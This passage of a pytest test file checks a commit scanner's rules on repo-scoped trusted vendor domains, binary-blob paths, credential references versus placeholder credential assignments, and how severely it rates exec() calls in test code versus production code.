    """This repo ships no organisation-specific patterns; config supplies them."""
    line = f'COOKIE = "INTERNALCOOKIE={FAKE_HIGH_ENTROPY}"'
    assert ac.scan_added_line("app/client.py", line) == []


def test_repo_override_is_scoped_to_that_repo(root: Path) -> None:
    """A vendor trusted on one repo must stay untrusted on the others."""
    scope_path = write_scope(
        root,
        repo_overrides={
            "vendor-repo": {"allowed_domains": ["vendor.example"]},
        },
    )
    for name in ("vendor-repo", "other-repo"):
        repo = make_repo(root, name, email="eng@vendor.example", author_name="Vendor")
        commit(repo, "feat: cdn tweak", {"a.py": "x = 1\n"})

    _, vendor, _ = run_scan(
        scope_path, "vendor-repo", "--no-api", "--families", "identity"
    )
    assert "author-email-unknown-domain" not in rules_in(vendor)

    _, other, _ = run_scan(
        scope_path, "other-repo", "--no-api", "--families", "identity"
    )
    assert "author-email-unknown-domain" in rules_in(other), (
        "the override must not leak to repos it does not name"
    )


def test_binary_finding_reports_its_path(root: Path) -> None:
    """Binary diffs carry no `+++ b/` line; the path must come from the header."""
    repo = make_repo(root, "withblob")
    (repo / "assets").mkdir()
    (repo / "assets" / "blob.bin").write_bytes(bytes(range(256)) * 8)
    git(repo, "add", "-A")
    git(repo, "commit", "-q", "-m", "chore: add asset")
    _, payload, _ = run_scan(
        write_scope(root), "withblob", "--no-api", "--families", "content"
    )
    blobs = [f for f in findings_in(payload) if f["rule"] == "binary-blob-added"]
    assert blobs and blobs[0]["path"] == "assets/blob.bin"


@pytest.mark.parametrize(
    "line",
    [
        # Naming, locating or configuring a credential is not holding one. These
        # fired across every Terraform locals.tf in the fleet.
        '  secret_key_name          = "pe-prod-signing-key"',
        '  secret_manager_arn       = "arn:aws:secretsmanager:us-east-1:1234:secret:x"',
        "  token_expiration_seconds = 3600",
        '  grafana_operator_secret_rotation_schedule = "rate(30 days)"',
        '  api_key_required = "true"',
        '  secret_id = "pe-prod/signing"',
        '  password_policy_enabled = "yes"',
    ],
)
def test_credential_references_are_not_credentials(line: str) -> None:
    assert ac.scan_added_line("terraform/locals.tf", line) == [], (
        f"false positive on a credential reference: {line.strip()!r}"
    )


@pytest.mark.parametrize(
    "line",
    [
        f'    api_key = "{FAKE_HIGH_ENTROPY}"',
        f'    password = "{FAKE_HIGH_ENTROPY}"',
    ],
)
def test_real_credential_assignment_still_fires(line: str) -> None:
    """The reference filter must not blunt the actual shape-only detection."""
    assert "secret-added" in [
        r for r, _s, _w in ac.scan_added_line("app/conf.py", line)
    ]


def test_obfuscation_in_tests_is_low_not_high() -> None:
    """`exec()` in a module-export test is a harness, not a payload."""
    in_test = ac.scan_added_line("tests/unit/test_exports.py", "    exec(src, ns)")
    in_prod = ac.scan_added_line("app/loader.py", "    exec(src, ns)")
    assert in_test[0][1] == ac.LOW
    assert in_prod[0][1] == ac.HIGH
